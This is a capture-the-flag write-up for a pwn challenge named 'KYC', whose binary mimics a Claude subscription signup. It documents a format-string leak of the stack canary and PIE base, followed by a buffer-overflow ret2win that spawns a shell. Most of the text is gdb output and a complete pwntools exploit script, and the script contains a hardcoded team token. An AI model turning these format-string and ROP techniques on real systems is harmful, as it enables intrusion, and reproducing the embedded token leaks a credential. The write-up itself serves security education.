# KYC
Checking binary protections:
```sh
$ checksec --file kyc       
[*] '/home/kali/ctf/blahaj-quals-2026/pwn/kyc/kyc'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```

Main function:
```c
unsigned __int64 kyc()
{
  char s[104]; // [rsp+0h] [rbp-70h] BYREF
  unsigned __int64 v2; // [rsp+68h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  puts(
    "Welcome to your new Claude Max 20x subscription! Before we activate your subscription, we need to verify some details.");
  puts("Could you provide us with your name?");
  fgets(s, 128, stdin);
  printf("Thank you ");
  printf(s);
  puts("!");
  printf(
    "Now, please enter your age. According to Claude's consumer terms and conditions, you have to be at least 18 years of"
    " age to use Claude.");
  fgets(s, 128, stdin);
  if ( atoi(s) > 17 )
    printf("Welcome to Claude!");
  else
    printf("You are too young to use Claude! Get out!");
  return v2 - __readfsqword(0x28u);
}
```

There is a win function located at 0x11FA as well.

There are 2 vulnerabilities:
1. Format string vulnerability
2. Buffer overflow vulnerability in `s`

Since PIE and canary is enabled, we need to use the format string vuln to obtain a PIE leak and canary, then ROP to the win function.

We can send a string `%6$p` to see where our input is on the stack. Breaking after puts:
```gdb
pwndbg> brva 0x128C
Breakpoint 1 at 0x55555555528c
pwndbg> c
Continuing.
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/usr/lib/x86_64-linux-gnu/libthread_db.so.1".
Welcome to your new Claude Max 20x subscription! Before we activate your subscription, we need to verify some details.
Could you provide us with your name?
%6$p
Thank you 0xa70243625
...

pwndbg> stack 50
00:0000│ rsp 0x7fffffffd9b0 ◂— 0xa70243625 /* '%6$p\n' */
01:0008│-068 0x7fffffffd9b8 —▸ 0x7ffff7e361e9 (_IO_file_setbuf+9) ◂— test rax, rax
02:0010│-060 0x7fffffffd9c0 —▸ 0x7ffff7f934e0 (_IO_2_1_stderr_) ◂— 0xfbad2087
03:0018│-058 0x7fffffffd9c8 —▸ 0x7ffff7e2c2ca (setvbuf+250) ◂— cmp rax, 1
04:0020│-050 0x7fffffffd9d0 ◂— 0x10000
05:0028│-048 0x7fffffffd9d8 ◂— 0x218c032900000000
06:0030│-040 0x7fffffffd9e0 ◂— 0xbd00000006
07:0038│-038 0x7fffffffd9e8 ◂— 0
... ↓        4 skipped
0c:0060│-010 0x7fffffffda10 —▸ 0x7fffffffdb58 —▸ 0x7fffffffdf50 ◂— 0x5245545f5353454c ('LESS_TER')
0d:0068│-008 0x7fffffffda18 ◂— 0x9aaca271d942e100
0e:0070│ rbp 0x7fffffffda20 —▸ 0x7fffffffda30 —▸ 0x7fffffffdb48 —▸ 0x7fffffffdf23 ◂— '/home/kali/ctf/blahaj-quals-2026/pwn/kyc/kyc'
0f:0078│+008 0x7fffffffda28 —▸ 0x555555555327 (main+24) ◂— mov eax, 0
```

We see that our input is stored at the 6th offset. 

Then, we can calculate canary offset and PIE offset, which are stored at `0x7fffffffda18` and `0x7fffffffda28` respectively:
```gdb
pwndbg> p/x 6 + (0x7fffffffda18 - 0x7fffffffd9b0)/8
$1 = 0x13
pwndbg> p/x 6 + (0x7fffffffda28-0x7fffffffd9b0)/8
$2 = 0x15
```

So our second payload will be:
```python
b"1".ljust(0x68, b"\x00") + p64(canary) + p64(0) + p64(elf.sym.win)
```

Sending the payload, we get movaps error, so just add an additional ret gadget before our ROP.
```sh
$ ropper --file kyc --nocolor | grep ": ret;"     
[INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
0x0000000000001016: ret;
```

Updated payload
```python
b"1".ljust(0x68, b"\x00") + p64(canary) + p64(0) + p64(elf.address + 0x1016) + p64(elf.sym.win)
```

However if we add this our payload exceeds the maximum buffer size by fgets.

To resolve this, we will jump to the middle of win, skipping the function header:
```gdb
pwndbg> disass win
Dump of assembler code for function win:
   0x00000000000011fa <+0>:     push   rbp
   0x00000000000011fb <+1>:     mov    rbp,rsp
   0x00000000000011fe <+4>:     lea    rax,[rip+0xe03]        # 0x2008
   0x0000000000001205 <+11>:    mov    rdi,rax
   0x0000000000001208 <+14>:    call   0x1050 <system@plt>
   0x000000000000120d <+19>:    nop
   0x000000000000120e <+20>:    pop    rbp
   0x000000000000120f <+21>:    ret
```

I.e. jump to offset 0x11fe instead.

Final payload:
```python
payload = b"1".ljust(0x68, b"\x00") + p64(canary) + p64(0) + p64(elf.address + 0x11fe)
```

Exploit script:
```python
from pwn import *
# Binary filename
exe = './kyc'

# Allows you to switch between local/GDB/remote from terminal
def start(argv=[], *a, **kw):
    if args.GDB:  # Set GDBscript below
        context.terminal = ["tmux", "splitw", "-h"]
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:  # ('server', 'port')
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:  # Run locally
        return process([exe] + argv, *a, **kw)

sla = lambda a, b: io.sendlineafter(a, b)
sa = lambda a, b: io.sendafter(a, b)
sl = lambda a: io.sendline(a)
s = lambda a: io.send(a)
rl = lambda: io.recvline()
ru = lambda a: io.recvuntil(a)
rn = lambda a: io.recvn(a)
uu32 = lambda data: u32(data.ljust(4, b'\x00'))
uu64 = lambda data: u64(data.ljust(8, b'\x00'))

# Specify GDB script here (breakpoints etc)
gdbscript = '''
init-pwndbg
brva 0x130e
continue
'''.format(**locals())

# This will automatically get context arch, bits, os etc
elf = context.binary = ELF(exe, checksec=False)
# Change logging level to help with debugging (error/warning/info/debug)
context.log_level = 'debug'

# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

# Lib-C library, can use pwninit/patchelf to patch binary
libc = elf.libc
# ld = ELF("./ld-2.27.so")

# Pass in pattern_size, get back EIP/RIP offset
offset = 0

# Start program
io = start()


if args.REMOTE:
    print(io.recv().decode())
    sl(input("Solution:").encode())
    sla(b"team token:", b"Qm4G9lJoDbOsXvlLJ7xK70JhAH63MKaOBEh4-AAMDkcrm0VQu4cTCZ4ZPqBc7zRGjsfkHnb-wQE_xyS8VRoSeNwBrGJRmG9pPdOiFAXpUoQNoXiVUmvbkl62vARc")

# send format string
sla(b"?", b"%19$p %21$p")

ru(b"Thank you ")

canary, pie_leak = map(lambda x: int(x,16), rl().decode().split())

elf.address = pie_leak - 0x1327
info(f"[+] Canary leak: {hex(canary)}")
info(f"[+] Pie leak: {hex(elf.address)}")

payload = b"1".ljust(0x68, b"\x00") + p64(canary) + p64(0) + p64(elf.address + 0x11fe)
sla(b"to use Claude.", payload)

# Got Shell?
io.interactive()
```